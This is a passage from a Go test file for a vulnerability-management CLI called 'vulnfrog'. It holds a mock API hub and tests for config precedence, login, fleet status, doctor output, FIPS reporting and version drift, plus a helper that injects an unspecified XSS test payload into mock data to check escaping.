		pending := h.devicePending
		h.mu.Unlock()
		if poll <= pending {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusBadRequest)
			_ = json.NewEncoder(w).Encode(map[string]string{"error": "authorization_pending"})
			return
		}
		writeJSON(h.deviceTokens)
	case path == "/oauth/revoke" && r.Method == http.MethodPost:
		var req struct {
			Token string `json:"token"`
		}
		_ = json.Unmarshal(body, &req)
		h.mu.Lock()
		h.revokedTokens = append(h.revokedTokens, req.Token)
		h.mu.Unlock()
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/workspaces" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"workspaces": h.workspaces})
	case path == "/api/v1/workspaces" && r.Method == http.MethodPost:
		writeJSON(h.createdWS)
	case strings.HasPrefix(path, "/api/v1/workspaces/") && r.Method == http.MethodDelete:
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/roles" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"roles": h.roles})
	case path == "/api/v1/roles" && r.Method == http.MethodPost:
		writeJSON(h.createdRole)
	case strings.HasPrefix(path, "/api/v1/roles/") && r.Method == http.MethodPatch:
		writeJSON(h.updatedRole)
	case strings.HasPrefix(path, "/api/v1/roles/") && r.Method == http.MethodDelete:
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/members" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"members": h.members})
	case strings.HasPrefix(path, "/api/v1/members/") && r.Method == http.MethodPatch:
		writeJSON(h.updatedMember)
	case strings.HasPrefix(path, "/api/v1/members/") && r.Method == http.MethodDelete:
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/invites" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"invites": h.invites})
	case path == "/api/v1/invites" && r.Method == http.MethodPost:
		writeJSON(h.createdInvite)
	case path == "/api/v1/invites/accept" && r.Method == http.MethodPost:
		writeJSON(h.acceptedInvite)
	case strings.HasPrefix(path, "/api/v1/invites/") && r.Method == http.MethodDelete:
		writeJSON(map[string]bool{"ok": true})
	case strings.HasPrefix(path, "/api/v1/hosts/") && strings.HasSuffix(path, "/move") && r.Method == http.MethodPost:
		writeJSON(h.moveHost)
	case strings.HasPrefix(path, "/api/v1/hosts/") && strings.Contains(path, "/tags"):
		rest := strings.TrimPrefix(path, "/api/v1/hosts/")
		idx := strings.Index(rest, "/tags")
		hostID := rest[:idx]
		tail := strings.TrimPrefix(rest[idx+len("/tags"):], "/")
		h.mu.Lock()
		var target *models.Host
		for i := range h.hosts {
			if h.hosts[i].ID == hostID {
				target = &h.hosts[i]
				break
			}
		}
		if target == nil {
			h.mu.Unlock()
			notFound()
			return
		}
		if target.Tags == nil {
			target.Tags = map[string]string{}
		}
		switch {
		case r.Method == http.MethodGet && tail == "":
			writeJSON(map[string]any{"tags": target.Tags})
		case r.Method == http.MethodPut && tail == "":
			var req struct {
				Tags map[string]string `json:"tags"`
			}
			_ = json.Unmarshal(body, &req)
			if req.Tags == nil {
				req.Tags = map[string]string{}
			}
			if err := models.ValidateHostTags(req.Tags); err != nil {
				w.WriteHeader(http.StatusBadRequest)
				_ = json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				break
			}
			target.Tags = req.Tags
			writeJSON(map[string]any{"tags": target.Tags})
		case r.Method == http.MethodPatch && tail == "":
			var req struct {
				Set   map[string]string `json:"set"`
				Unset []string          `json:"unset"`
			}
			_ = json.Unmarshal(body, &req)
			for k, v := range req.Set {
				target.Tags[k] = v
			}
			for _, k := range req.Unset {
				delete(target.Tags, k)
			}
			if err := models.ValidateHostTags(target.Tags); err != nil {
				w.WriteHeader(http.StatusBadRequest)
				_ = json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				break
			}
			writeJSON(map[string]any{"tags": target.Tags})
		case r.Method == http.MethodDelete && tail != "":
			delete(target.Tags, tail)
			writeJSON(map[string]any{"tags": target.Tags})
		default:
			notFound()
		}
		h.mu.Unlock()
	case path == "/api/v1/hosts" && r.Method == http.MethodGet:
		h.mu.Lock()
		hosts := append([]models.Host{}, h.hosts...)
		h.mu.Unlock()
		if rawTags := query["tag"]; len(rawTags) > 0 {
			filter, err := models.ParseTagPairs(rawTags)
			if err != nil {
				w.WriteHeader(http.StatusBadRequest)
				_ = json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			filtered := make([]models.Host, 0, len(hosts))
			for _, host := range hosts {
				if models.MatchHostTags(host.Tags, filter) {
					filtered = append(filtered, host)
				}
			}
			hosts = filtered
		}
		writeJSON(map[string]any{"hosts": hosts})
	case strings.HasPrefix(path, "/api/v1/hosts/") && strings.HasSuffix(path, "/risk-graph") && r.Method == http.MethodGet:
		hostID := strings.TrimSuffix(strings.TrimPrefix(path, "/api/v1/hosts/"), "/risk-graph")
		graph, ok := h.riskGraphs[hostID]
		if !ok {
			notFound()
			return
		}
		writeJSON(graph)
	case strings.HasPrefix(path, "/api/v1/hosts/"):
		id := strings.TrimPrefix(path, "/api/v1/hosts/")
		detail, ok := h.detail[id]
		if !ok {
			notFound()
			return
		}
		writeJSON(detail)
	case path == "/api/v1/attack-surface":
		entries := make([]models.AttackSurfaceEntry, 0, len(h.surface))
		for _, entry := range h.surface {
			if v := query.Get("host_id"); v != "" && entry.HostID != v {
				continue
			}
			if v := query.Get("severity"); v != "" && !strings.EqualFold(string(entry.ExposureRisk), v) {
				continue
			}
			entries = append(entries, entry)
		}
		writeJSON(map[string]any{"entries": entries})
	case path == "/api/v1/attack-paths" && r.Method == http.MethodGet:
		resp := h.attackPaths
		paths := make([]models.AttackPath, 0, len(resp.Paths))
		for _, p := range resp.Paths {
			if ref := query.Get("host_id"); ref != "" && p.HostID != ref && !strings.EqualFold(p.Hostname, ref) {
				continue
			}
			if v := query.Get("severity"); v != "" && !strings.EqualFold(string(p.Severity), v) {
				continue
			}
			paths = append(paths, p)
		}
		resp.Paths = paths
		resp.TotalPaths = len(paths)
		writeJSON(resp)
	case path == "/api/v1/advisories/refresh" && r.Method == http.MethodPost:
		writeJSON(h.advisories)
	case path == "/api/v1/findings/suppress" && r.Method == http.MethodPost:
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/findings/unsuppress" && r.Method == http.MethodPost:
		writeJSON(map[string]bool{"ok": true})
	case strings.HasPrefix(path, "/api/v1/findings/") && strings.HasSuffix(path, "/resolve") && r.Method == http.MethodPost:
		id := strings.TrimSuffix(strings.TrimPrefix(path, "/api/v1/findings/"), "/resolve")
		h.mu.Lock()
		idx := -1
		for i := range h.findings {
			if h.findings[i].ID == id {
				idx = i
				break
			}
		}
		var finding models.Finding
		if idx >= 0 {
			finding = h.findings[idx]
		}
		h.mu.Unlock()
		if idx < 0 {
			notFound()
			return
		}
		if finding.Category != models.CategoryLogs && finding.Category != models.CategoryRuntime {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte(`{"error":"only event-driven findings (logs, runtime) can be resolved manually; use suppress for posture findings"}`))
			return
		}
		resolvedAt := time.Now().UTC()
		finding.Status = models.FindingStatusResolved
		finding.ResolvedAt = &resolvedAt
		h.mu.Lock()
		h.findings[idx] = finding
		h.mu.Unlock()
		writeJSON(map[string]any{"ok": true, "finding": finding})
	case path == "/api/v1/findings":
		q := strings.ToLower(strings.TrimSpace(query.Get("q")))
		filtered := make([]models.Finding, 0, len(h.findings))
		for _, f := range h.findings {
			if v := query.Get("status"); v != "" && !strings.EqualFold(string(f.Status), v) {
				continue
			}
			if v := query.Get("severity"); v != "" && !strings.EqualFold(string(f.Severity), v) {
				continue
			}
			if v := query.Get("category"); v != "" && !strings.EqualFold(string(f.Category), v) {
				continue
			}
			if v := query.Get("host_id"); v != "" && f.HostID != v {
				continue
			}
			if q != "" && !findingMatchesQuery(f, q) {
				continue
			}
			filtered = append(filtered, f)
		}
		if raw := query.Get("limit"); raw != "" {
			if limit, err := strconv.Atoi(raw); err == nil && limit > 0 && len(filtered) > limit {
				filtered = filtered[:limit]
			}
		}
		writeJSON(map[string]any{"findings": filtered})
	case path == "/api/v1/triage" && r.Method == http.MethodPost:
		var req models.TriageRequest
		_ = json.Unmarshal(body, &req)
		if req.CVEID != "" && req.CVEID != "CVE-2024-6387" {
			notFound()
			return
		}
		writeJSON(h.triage)
	case path == "/api/v1/inventory":
		switch query.Get("type") {
		case "packages":
			writeJSON(h.packages)
		case "containers":
			writeJSON(h.containers)
		case "services":
			writeJSON(h.services)
		default:
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte(`{"error":"unknown inventory type"}`))
		}
	case path == "/api/v1/logs":
		writeJSON(h.logs)
	case path == "/api/v1/crypto":
		writeJSON(h.crypto)
	case path == "/api/v1/audit":
		writeJSON(h.audit)
	case path == "/api/v1/audit/verify":
		res := h.auditVerify
		if ws := strings.TrimSpace(r.Header.Get("X-Workspace-ID")); ws != "" {
			res.WorkspaceID = ws
			res.Checkpoint.WorkspaceID = ws
		}
		if raw := strings.TrimSpace(query.Get("checkpoint")); raw != "" {
			parts := strings.Split(raw, ":")
			var ws, seqPart, hashPart string
			switch len(parts) {
			case 2:
				seqPart, hashPart = parts[0], parts[1]
			case 3:
				ws, seqPart, hashPart = parts[0], parts[1], parts[2]
			}
			matched := (ws == "" || ws == res.WorkspaceID) &&
				seqPart == fmt.Sprintf("%d", res.Checkpoint.Seq) &&
				strings.EqualFold(hashPart, res.Checkpoint.HeadHash)
			res.CheckpointVerified = &matched
			if !matched {
				res.Valid = false
				res.Status = models.AuditVerifyStatusTampered
				res.Issues = append(res.Issues, models.AuditVerifyIssue{
					Kind: "checkpoint_hash_mismatch", Seq: res.Checkpoint.Seq, Detail: "checkpoint head hash does not match chain entry",
				})
			}
			if matched && h.auditCheckpointVerifiedNone {
				res.CheckpointVerified = nil
			}
			if matched && h.auditCheckpointVerifiedFalse {
				unverified := false
				res.CheckpointVerified = &unverified
			}
		}
		writeJSON(res)
	case path == "/api/v1/policy" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"policy": h.policy})
	case path == "/api/v1/policy" && r.Method == http.MethodPut:
		var req PolicyUpdateRequest
		_ = json.Unmarshal(body, &req)
		policy := h.policy
		if req.MinAlertSeverity != nil {
			policy.MinAlertSeverity = models.Severity(*req.MinAlertSeverity)
		}
		if req.DefaultAlertSeverity != nil {
			policy.DefaultAlertSeverity = models.Severity(*req.DefaultAlertSeverity)
		}
		if req.AlertCooldownMinutes != nil {
			policy.AlertCooldownMinutes = *req.AlertCooldownMinutes
		}
		if req.CertWarnDays != nil {
			policy.CertWarnDays = *req.CertWarnDays
		}
		if req.CertHighDays != nil {
			policy.CertHighDays = *req.CertHighDays
		}
		if req.HeartbeatOfflineMins != nil {
			policy.HeartbeatOfflineMins = *req.HeartbeatOfflineMins
		}
		if req.EnableOSV != nil {
			policy.EnableOSV = *req.EnableOSV
		}
		if req.FedRAMPMode != nil {
			policy.FedRAMPMode = *req.FedRAMPMode
		}
		if req.ComplianceBaseline != nil {
			policy.ComplianceBaseline = *req.ComplianceBaseline
		}
		if req.FapolicydPolicy != nil {
			policy.FapolicydPolicy = *req.FapolicydPolicy
		}
		if req.RuntimeAllowlist != nil {
			policy.RuntimeAllowlist = *req.RuntimeAllowlist
		}
		if req.DefaultTriagePrompt != nil {
			policy.DefaultTriagePrompt = *req.DefaultTriagePrompt
		}
		if req.CanaryPaths != nil {
			policy.CanaryPaths = *req.CanaryPaths
		}
		h.mu.Lock()
		h.policy = policy
		h.mu.Unlock()
		writeJSON(map[string]any{"policy": policy})
	case path == "/api/v1/fim":
		writeJSON(h.fim)
	case path == "/api/v1/runtime/summary":
		writeJSON(h.runtime)
	case path == "/api/v1/runtime/events":
		writeJSON(h.runtimeEvents)
	case path == "/api/v1/enrollment-tokens" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"tokens": h.tokens})
	case path == "/api/v1/enrollment-tokens" && r.Method == http.MethodPost:
		writeJSON(h.createToken)
	case path == "/api/v1/pairings" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"pairings": h.pairings})
	case strings.HasPrefix(path, "/api/v1/pairings/") && strings.HasSuffix(path, "/approve") && r.Method == http.MethodPost:
		writeJSON(map[string]any{"pairing": h.approvedPair})
	case strings.HasPrefix(path, "/api/v1/pairings/") && strings.HasSuffix(path, "/reject") && r.Method == http.MethodPost:
		writeJSON(map[string]any{"pairing": h.rejectedPair})
	case path == "/api/v1/alert-channels" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"channels": h.channels})
	case path == "/api/v1/alert-channels" && r.Method == http.MethodPost:
		writeJSON(map[string]any{"channel": h.upsertChannel})
	case strings.HasPrefix(path, "/api/v1/alert-channels/") && strings.HasSuffix(path, "/test") && r.Method == http.MethodPost:
		writeJSON(h.alertTest)
	case strings.HasPrefix(path, "/api/v1/alert-channels/") && r.Method == http.MethodDelete:
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/alert-events" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"events": h.alertEvents})
	case path == "/api/v1/wakeups" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"wakeups": h.wakeups})
	case path == "/api/v1/wakeups" && r.Method == http.MethodPost:
		writeJSON(map[string]any{"wakeup": h.upsertWakeup})
	case strings.HasPrefix(path, "/api/v1/wakeups/") && r.Method == http.MethodPut:
		writeJSON(map[string]any{"wakeup": h.upsertWakeup})
	case path == "/api/v1/wakeups/events" && r.Method == http.MethodGet:
		writeJSON(map[string]any{"events": h.wakeupEvents})
	case strings.HasPrefix(path, "/api/v1/wakeups/") && strings.HasSuffix(path, "/test") && r.Method == http.MethodPost:
		writeJSON(h.wakeupTest)
	case strings.HasPrefix(path, "/api/v1/wakeups/") && r.Method == http.MethodDelete:
		writeJSON(map[string]bool{"ok": true})
	case path == "/api/v1/compliance/summary":
		writeJSON(h.compliance)
	case path == "/api/v1/compliance/poam.csv":
		w.Header().Set("Content-Type", "text/csv; charset=utf-8")
		_, _ = w.Write(h.poamCSV)
	case path == "/api/v1/compliance/oscal.json":
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write(h.oscalJSON)
	case path == "/mcp" && r.Method == http.MethodPost:
		writeJSON(map[string]any{
			"jsonrpc": "2.0",
			"id":      1,
			"result": map[string]any{
				"protocolVersion": "2025-03-26",
				"capabilities":    map[string]any{"tools": map[string]any{}},
				"serverInfo":      map[string]any{"name": "vulnfrog", "version": "0.6.0"},
			},
		})
	default:
		notFound()
	}
}

func (h *testHub) injectXSS(payload string) {
	h.hosts[0].Hostname = payload
	h.overview.Hosts = append([]models.Host{}, h.hosts...)
	h.surface[0].Hostname = payload
	h.findings[0].Title = payload
	h.findings[0].Remediation = payload
	detail := h.detail[h.hosts[0].ID]
	detail.Host = h.hosts[0]
	detail.Findings = append([]models.Finding{}, h.findings...)
	detail.AttackSurface = append([]models.AttackSurfaceEntry{}, h.surface...)
	h.detail[h.hosts[0].ID] = detail
}

type cliHarness struct {
	app        *cliApp
	out        bytes.Buffer
	errOut     bytes.Buffer
	configPath string
}

func newCLI(t *testing.T) *cliHarness {
	t.Helper()
	t.Setenv("VULNFROG_URL", "")
	t.Setenv("VULNFROG_API_KEY", "")
	h := &cliHarness{configPath: filepath.Join(t.TempDir(), "config.yaml")}
	h.app = newApp(&h.out, &h.errOut)
	h.app.configPath = h.configPath
	return h
}

func (h *cliHarness) run(args ...string) (int, string, string) {
	h.out.Reset()
	h.errOut.Reset()
	code := h.app.run(args)
	return code, h.out.String(), h.errOut.String()
}

func requireContains(t *testing.T, got, want string) {
	t.Helper()
	if !strings.Contains(got, want) {
		t.Fatalf("output missing %q\n--- output ---\n%s", want, got)
	}
}

func requireNotContains(t *testing.T, got, want string) {
	t.Helper()
	if strings.Contains(got, want) {
		t.Fatalf("output unexpectedly contains %q\n--- output ---\n%s", want, got)
	}
}

func requireValidJSON(t *testing.T, raw string) {
	t.Helper()
	if !json.Valid([]byte(strings.TrimSpace(raw))) {
		t.Fatalf("output is not valid JSON:\n%s", raw)
	}
}

func requireCode(t *testing.T, got, want int) {
	t.Helper()
	if got != want {
		t.Fatalf("exit code = %d, want %d", got, want)
	}
}

func TestConfigPrecedenceAndLogin(t *testing.T) {
	flagHub := newTestHub(t)
	envHub := newTestHub(t)
	fileHub := newTestHub(t)

	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{ServerURL: fileHub.url(), APIKey: "key-file"}); err != nil {
		t.Fatalf("save config: %v", err)
	}
	t.Setenv("VULNFROG_URL", envHub.url())
	t.Setenv("VULNFROG_API_KEY", "key-env")

	// Flags beat environment and config file.
	code, out, _ := h.run("status", "--json", "--url", flagHub.url(), "--key", "key-flag")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	if n := len(envHub.requestsFor("/api/v1/overview")); n != 0 {
		t.Fatalf("env hub received %d overview requests, want 0", n)
	}
	if n := len(fileHub.requestsFor("/api/v1/overview")); n != 0 {
		t.Fatalf("config hub received %d overview requests, want 0", n)
	}
	flagReqs := flagHub.requestsFor("/api/v1/overview")
	if len(flagReqs) != 1 {
		t.Fatalf("flag hub overview requests = %d, want 1", len(flagReqs))
	}
	if flagReqs[0].Auth != "Bearer key-flag" {
		t.Fatalf("flag hub auth = %q, want Bearer key-flag", flagReqs[0].Auth)
	}

	// Environment beats the config file.
	code, out, _ = h.run("status", "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	envReqs := envHub.requestsFor("/api/v1/overview")
	if len(envReqs) != 1 {
		t.Fatalf("env hub overview requests = %d, want 1", len(envReqs))
	}
	if envReqs[0].Auth != "Bearer key-env" {
		t.Fatalf("env hub auth = %q, want Bearer key-env", envReqs[0].Auth)
	}

	// Config file is the last resort.
	t.Setenv("VULNFROG_URL", "")
	t.Setenv("VULNFROG_API_KEY", "")
	code, out, _ = h.run("status", "--json")
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	fileReqs := fileHub.requestsFor("/api/v1/overview")
	if len(fileReqs) != 1 {
		t.Fatalf("config hub overview requests = %d, want 1", len(fileReqs))
	}
	if fileReqs[0].Auth != "Bearer key-file" {
		t.Fatalf("config hub auth = %q, want Bearer key-file", fileReqs[0].Auth)
	}

	// login validates health and an authenticated endpoint, then saves 0600.
	loginHub := newTestHub(t)
	login := newCLI(t)
	code, logOut, loginErr := login.run("login", "--url", loginHub.url(), "--key", "login-secret")
	requireCode(t, code, 0)
	if strings.TrimSpace(loginErr) != "" {
		t.Fatalf("unexpected stderr: %s", loginErr)
	}
	requireContains(t, logOut, "Saved credentials to")
	if n := len(loginHub.requestsFor("/api/v1/health")); n == 0 {
		t.Fatalf("login did not validate /api/v1/health")
	}
	overviewReqs := loginHub.requestsFor("/api/v1/overview")
	if len(overviewReqs) != 1 {
		t.Fatalf("login overview requests = %d, want 1", len(overviewReqs))
	}
	if overviewReqs[0].Auth != "Bearer login-secret" {
		t.Fatalf("login auth = %q, want Bearer login-secret", overviewReqs[0].Auth)
	}
	info, err := os.Stat(login.configPath)
	if err != nil {
		t.Fatalf("stat config: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("config permissions = %o, want 600", perm)
	}
	saved, err := loadConfigFile(login.configPath)
	if err != nil {
		t.Fatalf("load config: %v", err)
	}
	if saved.ServerURL != loginHub.url() || saved.APIKey != "login-secret" {
		t.Fatalf("saved config = %+v, want url %s key login-secret", saved, loginHub.url())
	}
}

func TestFleetCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"status"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Vulnfrog Fleet Security Overview")
	requireContains(t, out, "74/100")
	requireContains(t, out, "2 online / 1 offline / 3 total")
	requireContains(t, out, "FIPS 140-3: enabled")
	requireContains(t, out, "fedramp_moderate: readiness 86%")
	requireContains(t, out, "observed 2/3 hosts")
	requireContains(t, out, "unknown controls 1")
	requireContains(t, out, "1/3 eBPF sensors active")

	args = append([]string{"status", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"posture_score": 74`)
	requireContains(t, out, `"hostname": "prod-api-1"`)

	args = append([]string{"hosts"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "Public 203.0.113.10")
	requireContains(t, out, "Mesh 100.64.0.7")
	requireContains(t, out, "LAN 10.0.0.5")
	requireContains(t, out, "3 hosts (all)")

	cases := []struct {
		filter string
		want   []string
		absent []string
	}{
		{"public", []string{"prod-api-1"}, []string{"db-internal"}},
		{"internal", []string{"db-internal"}, []string{"prod-api-1"}},
		{"at_risk", []string{"prod-api-1"}, []string{"db-internal"}},
		{"offline", []string{"prod-api-2"}, []string{"prod-api-1"}},
	}
	for _, tc := range cases {
		args = append([]string{"hosts", "--filter", tc.filter}, base...)
		code, out, _ = h.run(args...)
		requireCode(t, code, 0)
		for _, want := range tc.want {
			requireContains(t, out, want)
		}
		for _, absent := range tc.absent {
			requireNotContains(t, out, absent)
		}
	}

	args = append([]string{"hosts", "--filter", "bogus"}, base...)
	code, _, _ = h.run(args...)
	requireCode(t, code, 2)

	args = append([]string{"hosts", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"filter": "all"`)
	requireContains(t, out, `"count": 3`)

	args = append([]string{"host", "prod-api-1"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "Network Trust Zones")
	requireContains(t, out, "Public: 203.0.113.10")
	requireContains(t, out, "Mesh:   100.64.0.7")
	requireContains(t, out, "LAN:    10.0.0.5")
	requireContains(t, out, "SSH root login enabled")
	requireContains(t, out, "Recent Drift")
	requireContains(t, out, "fim_content_changed")

	args = append([]string{"host", "prod-api-1", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"hostname": "prod-api-1"`)
	requireContains(t, out, `"findings"`)

	args = append([]string{"topology"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "PUBLIC INTERNET INGRESS")
	requireContains(t, out, "100.64.0.0/10")
	requireContains(t, out, "Private LAN")
	requireContains(t, out, "prod-api-1")

	args = append([]string{"topology", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"boundaries"`)
	requireContains(t, out, "100.64.0.0/10")
}

func TestDoctorReportsOIDCStatus(t *testing.T) {
	hub := newTestHub(t)
	hub.health.OIDCEnabled = true
	hub.health.OIDCDisplayName = "Okta"

	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"doctor"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "sso: Okta")
	requireNotContains(t, out, "test-key")

	args = append([]string{"doctor", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"oidc_enabled": true`)
	requireContains(t, out, `"oidc_display_name": "Okta"`)
	requireNotContains(t, out, "test-key")

	args = append([]string{"doctor", "--bundle"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "- sso: enabled (Okta)")
	requireNotContains(t, out, "test-key")

	hub.health.OIDCEnabled = false
	hub.health.OIDCDisplayName = ""
	code, out, _ = h.run(append([]string{"doctor", "--bundle"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "- sso: disabled")
}

func TestReadPasswordPrompt(t *testing.T) {
	t.Parallel()
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"newline", "s3cret\n", "s3cret"},
		{"crlf", "s3cret\r\n", "s3cret"},
		{"eof_without_newline", "s3cret", "s3cret"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			var out bytes.Buffer
			got, err := readPasswordPrompt(strings.NewReader(tc.in), &out, "Password: ")
			if err != nil {
				t.Fatalf("readPasswordPrompt: %v", err)
			}
			if got != tc.want {
				t.Fatalf("password = %q, want %q", got, tc.want)
			}
			if out.String() != "Password: " {
				t.Fatalf("prompt output = %q, want %q", out.String(), "Password: ")
			}
		})
	}
}

func TestVersionJSONReportsFIPS(t *testing.T) {
	h := newCLI(t)
	code, out, errOut := h.run("version", "--json")
	requireCode(t, code, 0)
	if errOut != "" {
		t.Fatalf("version --json stderr: %s", errOut)
	}
	var got struct {
		FIPSBuild         bool   `json:"fips_build"`
		FIPSEnabled       bool   `json:"fips_enabled"`
		FIPSEnforced      bool   `json:"fips_enforced"`
		FIPSModuleVersion string `json:"fips_module_version"`
	}
	if err := json.Unmarshal([]byte(out), &got); err != nil {
		t.Fatalf("decode version json: %v\n%s", err, out)
	}
	if got.FIPSBuild != version.IsFIPS() {
		t.Errorf("fips_build = %t, want %t", got.FIPSBuild, version.IsFIPS())
	}
	if got.FIPSEnabled != version.FIPSEnabled() {
		t.Errorf("fips_enabled = %t, want %t", got.FIPSEnabled, version.FIPSEnabled())
	}
	if got.FIPSEnforced != version.FIPSEnforced() {
		t.Errorf("fips_enforced = %t, want %t", got.FIPSEnforced, version.FIPSEnforced())
	}
	if got.FIPSModuleVersion != version.FIPSModuleVersion() {
		t.Errorf("fips_module_version = %q, want %q", got.FIPSModuleVersion, version.FIPSModuleVersion())
	}
}

func TestHealthResponseFIPSStatusLabel(t *testing.T) {
	t.Parallel()
	tru, fal := true, false
	cases := []struct {
		name      string
		health    HealthResponse
		wantOn    bool
		wantLabel string
	}{
		{
			name:      "legacy build flag only",
			health:    HealthResponse{FIPSBuild: true},
			wantOn:    true,
			wantLabel: "enabled",
		},
		{
			name:      "runtime disabled despite build",
			health:    HealthResponse{FIPSBuild: true, FIPSEnabled: &fal},
			wantOn:    false,
			wantLabel: "disabled",
		},
		{
			name:      "runtime disabled with module",
			health:    HealthResponse{FIPSBuild: true, FIPSEnabled: &fal, FIPSModuleVersion: "v1.0.0"},
			wantOn:    false,
			wantLabel: "disabled (module v1.0.0)",
		},
		{
			name:      "enabled with module",
			health:    HealthResponse{FIPSBuild: true, FIPSEnabled: &tru, FIPSEnforced: &fal, FIPSModuleVersion: "v1.0.0"},
			wantOn:    true,
			wantLabel: "enabled (module v1.0.0)",
		},
		{
			name:      "strict enforced with module",
			health:    HealthResponse{FIPSBuild: true, FIPSEnabled: &tru, FIPSEnforced: &tru, FIPSModuleVersion: "v1.0.0"},
			wantOn:    true,
			wantLabel: "enabled (enforced, module v1.0.0)",
		},
	}
	for _, tc := range cases {
		if got := tc.health.fipsEffectiveEnabled(); got != tc.wantOn {
			t.Errorf("%s: fipsEffectiveEnabled() = %t, want %t", tc.name, got, tc.wantOn)
		}
		if got := tc.health.fipsStatusLabel(); got != tc.wantLabel {
			t.Errorf("%s: fipsStatusLabel() = %q, want %q", tc.name, got, tc.wantLabel)
		}
	}
}

func TestVersionDriftHelpers(t *testing.T) {
	t.Parallel()
	cases := []struct {
		agent, hub string
		want       bool
	}{
		{"0.6.0", "0.6.0", false},
		{"v0.6.0", "0.6.0", false},
		{" 0.6.0 ", "v0.6.0", false},
		{"0.5.2", "0.6.0", true},
		{"", "0.6.0", false},
		{"0.6.0", "", false},
	}
	for _, tc := range cases {
		if got := hasVersionDrift(tc.agent, tc.hub); got != tc.want {
			t.Fatalf("hasVersionDrift(%q, %q) = %t, want %t", tc.agent, tc.hub, got, tc.want)
		}
	}
	if got := normalizeVersion(" v0.10.0 "); got != "0.10.0" {
		t.Fatalf("normalizeVersion = %q, want 0.10.0", got)
	}
}

func TestStatusVersionDrift(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Version Drift      1/3 hosts differ from server 0.6.0 (prod-api-2:0.5.2) - run 'vulnfrog-agent upgrade'")
	requireNotContains(t, out, "enroll ssh --upgrade")

	code, out, _ = h.run(append([]string{"status", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"version_drift"`)
	requireContains(t, out, `"server_version": "0.6.0"`)
	requireContains(t, out, `"drifted_count": 1`)
	requireContains(t, out, `"hostname": "prod-api-2"`)
	requireContains(t, out, `"agent_version": "0.5.2"`)

	hub.hosts[2].AgentVersion = "0.6.0"
	hub.overview.Hosts = append([]models.Host{}, hub.hosts...)

	code, out, _ = h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireNotContains(t, out, "Version Drift")

	code, out, _ = h.run(append([]string{"status", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireNotContains(t, out, `"version_drift"`)
}

func TestStatusSignalBeforeDiagnostics(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	posture := strings.Index(out, "Posture: 74/100")
	findings := strings.Index(out, "Open Findings")
	top := strings.Index(out, "Top Priority Findings / Attack Paths")
	footer := strings.Index(out, "Server: ")
	if posture < 0 || findings < 0 || top < 0 || footer < 0 {
		t.Fatalf("missing expected sections in status output:\n%s", out)
	}
	if !(posture < findings && findings < top && top < footer) {
		t.Fatalf("expected signal before footer, got posture=%d findings=%d top=%d footer=%d\n%s", posture, findings, top, footer, out)
	}
